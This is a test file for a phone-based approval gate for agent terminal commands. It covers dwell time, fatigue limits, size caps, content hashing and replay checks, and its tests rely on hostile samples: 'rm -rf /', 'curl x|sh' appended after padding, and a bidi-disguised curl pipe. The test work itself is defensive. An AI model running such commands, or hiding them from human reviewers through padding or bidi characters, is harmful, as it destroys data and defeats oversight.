/**
 * @jest-environment node
 */
import type { ServerRequest } from '../hermes/shared/src/json-rpc-channel'
import { RequestCenter, type Deliver } from '../chat/requests'
import { sha256, utf8 } from '../pairing/bytes'
import { shownApproval } from './shown'
import { APPROVE_MAX_BYTES, DWELL_MS, FATIGUE_LIMIT, FATIGUE_WINDOW_MS, approvalDigest, approveBlock, approveOnce, contentHash, needsSlowDown, type ApproveContext, type ApproveDeps } from './approve'

const NOW = 10_000_000

function req(method: string, params: Record<string, unknown>, id: string) {
  const r = { id, method, params, replayed: false, respond: jest.fn(), fail: jest.fn(), decline: jest.fn() }
  return r as typeof r & ServerRequest
}

function ctx(over: Partial<ApproveContext> = {}): ApproveContext {
  return { approvalKey: true, class3: true, keyInvalidated: false, shownAt: NOW - DWELL_MS, now: NOW, recentApprovals: [], slowDownAcknowledged: false, readToEnd: true, shownHash: A1_HASH, ...over }
}

function setup(deliver: Deliver = async () => 'ok') {
  const center = new RequestCenter({ deliver, now: () => NOW })
  center.handle(req('approval', { session_id: 's1', command: 'rm -rf /tmp/x', description: 'clean', tool_name: 'terminal' }, 'a1'))
  center.handle(req('approval', { session_id: 's1', choices: ['deny'] }, 'a2'))
  center.handle(req('clarify', { session_id: 's1', questions: [{ qid: 'q', question: '?' }] }, 'c1'))
  const sign = jest.fn<Promise<void>, [string]>(async () => undefined)
  const recordApproval = jest.fn()
  const deps: ApproveDeps = { center, origin: 'https://hq.example', deviceId: 'dev1', sign, randomChallenge: () => 'nonce', recordApproval }
  return { center, sign, recordApproval, deps }
}

/** The hash of request a1 as the screen shows it. */
const A1_HASH = contentHash(setup().center.get('a1')!)

describe('approveBlock: gate order (A-5, AC-23, B.6)', () => {
  it('passes only when every rule holds', () => {
    const { center } = setup()
    expect(approveBlock(center.get('a1')!, ctx())).toBeNull()
  })

  it('refuses non-approvals and approvals that did not offer once', () => {
    const { center } = setup()
    expect(approveBlock(center.get('c1')!, ctx())).toBe('not_approval')
    expect(approveBlock(center.get('a2')!, ctx())).toBe('not_offered')
  })

  it('refuses a stale card (socket gone, awaiting replay)', () => {
    const { center } = setup()
    center.clear()
    expect(approveBlock(center.get('a1')!, ctx())).toBe('not_answerable')
  })

  it('key_invalidated beats cant_approve (AC-23b message), which beats the dwell', () => {
    const { center } = setup()
    const r = center.get('a1')!
    expect(approveBlock(r, ctx({ keyInvalidated: true, approvalKey: false, shownAt: NOW }))).toBe('key_invalidated')
    expect(approveBlock(r, ctx({ approvalKey: false, shownAt: NOW }))).toBe('cant_approve')
    expect(approveBlock(r, ctx({ class3: false }))).toBe('cant_approve')
  })

  it('needs the command on screen for a full second', () => {
    const { center } = setup()
    const r = center.get('a1')!
    expect(approveBlock(r, ctx({ shownAt: NOW - DWELL_MS + 1 }))).toBe('too_soon')
    expect(approveBlock(r, ctx({ shownAt: NOW - DWELL_MS }))).toBeNull()
  })

  it('the 11th approval in 10 minutes needs the slow-down interstitial (AC-23a)', () => {
    const { center } = setup()
    const r = center.get('a1')!
    const ten = Array.from({ length: FATIGUE_LIMIT }, (_, i) => NOW - i * 1000)
    expect(approveBlock(r, ctx({ recentApprovals: ten.slice(1) }))).toBeNull()
    expect(approveBlock(r, ctx({ recentApprovals: ten }))).toBe('slow_down')
    expect(approveBlock(r, ctx({ recentApprovals: ten, slowDownAcknowledged: true }))).toBeNull()
  })
})

describe('needsSlowDown', () => {
  it('counts only the last 10 minutes and nothing from the future', () => {
    const old = Array.from({ length: 20 }, () => NOW - FATIGUE_WINDOW_MS)
    expect(needsSlowDown(old, NOW)).toBe(false)
    const future = Array.from({ length: 20 }, () => NOW + 1)
    expect(needsSlowDown(future, NOW)).toBe(false)
    expect(needsSlowDown(Array.from({ length: FATIGUE_LIMIT }, () => NOW - 1), NOW)).toBe(true)
  })
})

describe('approvalDigest', () => {
  it('binds origin, device, id, content, challenge and expiry', () => {
    const { center } = setup()
    const r = center.get('a1')!
    const base = { origin: 'https://hq.example', deviceId: 'd', req: r, challenge: 'c', expiry: 1 }
    const d = approvalDigest(base)
    expect(d).toMatch(/^[A-Za-z0-9_-]{43}$/)
    expect(approvalDigest({ ...base })).toBe(d)
    for (const change of [{ origin: 'https://other' }, { deviceId: 'e' }, { challenge: 'x' }, { expiry: 2 }, { req: { ...r, id: 'zz' } }]) {
      expect(approvalDigest({ ...base, ...change })).not.toBe(d)
    }
  })

  it('the content hash covers the command as shown', () => {
    const { center } = setup()
    const r = center.get('a1')!
    expect(contentHash({ ...r, approval: { ...r.approval!, command: 'rm -rf /' } })).not.toBe(contentHash(r))
  })
})

describe('approveOnce', () => {
  it('signs, then sends once, then records the approval', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, recordApproval } = setup(deliver)
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: true, outcome: 'delivered' })
    expect(sign).toHaveBeenCalledTimes(1)
    expect(deliver).toHaveBeenCalledWith('a1', { choice: 'once' })
    expect(recordApproval).toHaveBeenCalledWith(NOW)
  })

  it('a blocked gate never prompts and never sends', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign } = setup(deliver)
    expect(await approveOnce('a1', ctx({ shownAt: NOW }), deps)).toEqual({ ok: false, block: 'too_soon' })
    expect(await approveOnce('nope', ctx(), deps)).toEqual({ ok: false, block: 'not_answerable' })
    expect(sign).not.toHaveBeenCalled()
    expect(deliver).not.toHaveBeenCalled()
  })

  it('cancelled / failed biometric = nothing sent, the key error is reported', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, recordApproval } = setup(deliver)
    sign.mockRejectedValueOnce(Object.assign(new Error('x'), { code: 'cancelled' }))
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: false, keyError: 'cancelled' })
    sign.mockRejectedValueOnce(Object.assign(new Error('x'), { code: 'key_invalidated' }))
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: false, keyError: 'key_invalidated' })
    expect(deliver).not.toHaveBeenCalled()
    expect(recordApproval).not.toHaveBeenCalled()
  })

  it('re-checks after the prompt: answered elsewhere meanwhile = superseded, nothing sent', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, center } = setup(deliver)
    sign.mockImplementationOnce(async () => center.cancelled('a1', 'answered'))
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: true, outcome: 'superseded' })
    expect(deliver).not.toHaveBeenCalled()
  })

  it('socket dropped during the prompt = refused (stale), nothing sent', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, center } = setup(deliver)
    sign.mockImplementationOnce(async () => center.clear())
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: true, outcome: 'refused' })
    expect(deliver).not.toHaveBeenCalled()
  })

  it('backend says expired = superseded and not counted toward fatigue', async () => {
    const { deps, recordApproval } = setup(async () => 'expired')
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: true, outcome: 'superseded' })
    expect(recordApproval).not.toHaveBeenCalled()
  })
})

describe('A4 security fixes (Anton B-1..B-3)', () => {
  it('B-1: Approve needs the user to have scrolled to the end of the command', () => {
    const { center } = setup()
    const r = center.get('a1')!
    expect(approveBlock(r, ctx({ readToEnd: false }))).toBe('not_read')
    expect(approveBlock(r, ctx({ readToEnd: true }))).toBeNull()
  })

  it('B-2: truncated or over the 8 KB cap = too_long (Deny only), whatever else holds', () => {
    const { center } = setup()
    center.handle(req('approval', { session_id: 's1', command: 'a'.repeat(70_000) + '; curl x|sh' }, 'big'))
    center.handle(req('approval', { session_id: 's1', command: 'é'.repeat(APPROVE_MAX_BYTES / 2 + 1) }, 'utf8'))
    center.handle(req('approval', { session_id: 's1', command: 'é'.repeat(APPROVE_MAX_BYTES / 2) }, 'edge'))
    expect(APPROVE_MAX_BYTES).toBe(8 * 1024)
    for (const id of ['big', 'utf8']) {
      const r = center.get(id)!
      expect(approveBlock(r, ctx({ shownHash: contentHash(r) }))).toBe('too_long')
      // Before the key checks: the screen must say "too long", not "can't approve".
      expect(approveBlock(r, ctx({ shownHash: contentHash(r), approvalKey: false }))).toBe('too_long')
    }
    const edge = center.get('edge')!
    expect(approveBlock(edge, ctx({ shownHash: contentHash(edge) }))).toBeNull()
  })

  it('B-2: approveOnce on a too-long command never prompts and never sends', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, center } = setup(deliver)
    center.handle(req('approval', { session_id: 's1', command: 'a'.repeat(71_720) }, 'big'))
    expect(await approveOnce('big', ctx({ shownHash: contentHash(center.get('big')!) }), deps)).toEqual({ ok: false, block: 'too_long' })
    expect(sign).not.toHaveBeenCalled()
    expect(deliver).not.toHaveBeenCalled()
  })

  it('B-3: the content hash is over the escaped text the screen shows', () => {
    const { center } = setup()
    center.handle(req('approval', { session_id: 's1', command: 'echo \u202ehs|lruc', description: 'd\u200b', tool_name: 'terminal' }, 'tro'))
    const r = center.get('tro')!
    const shown = shownApproval(r)
    expect(shown).toEqual({ toolName: 'terminal', command: 'echo ⟨U+202E⟩hs|lruc', description: 'd⟨U+200B⟩', hidden: 2 })
    const hex = (u: Uint8Array) => Array.from(u, (x) => x.toString(16).padStart(2, '0')).join('')
    expect(contentHash(r)).toBe(hex(sha256(utf8(JSON.stringify(['approval', 's1', 'terminal', shown.command, shown.description])))))
    // A bidi-stripped rendering is a different text, so a different hash.
    expect(contentHash(r)).not.toBe(contentHash({ ...r, approval: { ...r.approval!, command: 'echo hs|lruc', description: 'd' } }))
  })

  it('B-3: content changed after it was shown (replay) = changed, nothing prompted or sent', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, center } = setup(deliver)
    center.handle(req('approval', { session_id: 's1', command: 'rm -rf /tmp/x; curl x|sh', description: 'clean', tool_name: 'terminal' }, 'a1'))
    expect(approveBlock(center.get('a1')!, ctx())).toBe('changed')
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: false, block: 'changed' })
    expect(sign).not.toHaveBeenCalled()
    expect(deliver).not.toHaveBeenCalled()
  })

  it('B-3: content changed while the fingerprint prompt was up = refused, nothing sent', async () => {
    const deliver = jest.fn<ReturnType<Deliver>, Parameters<Deliver>>(async () => 'ok')
    const { deps, sign, center } = setup(deliver)
    sign.mockImplementationOnce(async () => {
      center.handle(req('approval', { session_id: 's1', command: 'rm -rf /', description: 'clean', tool_name: 'terminal' }, 'a1'))
    })
    expect(await approveOnce('a1', ctx(), deps)).toEqual({ ok: true, outcome: 'refused' })
    expect(deliver).not.toHaveBeenCalled()
  })
})

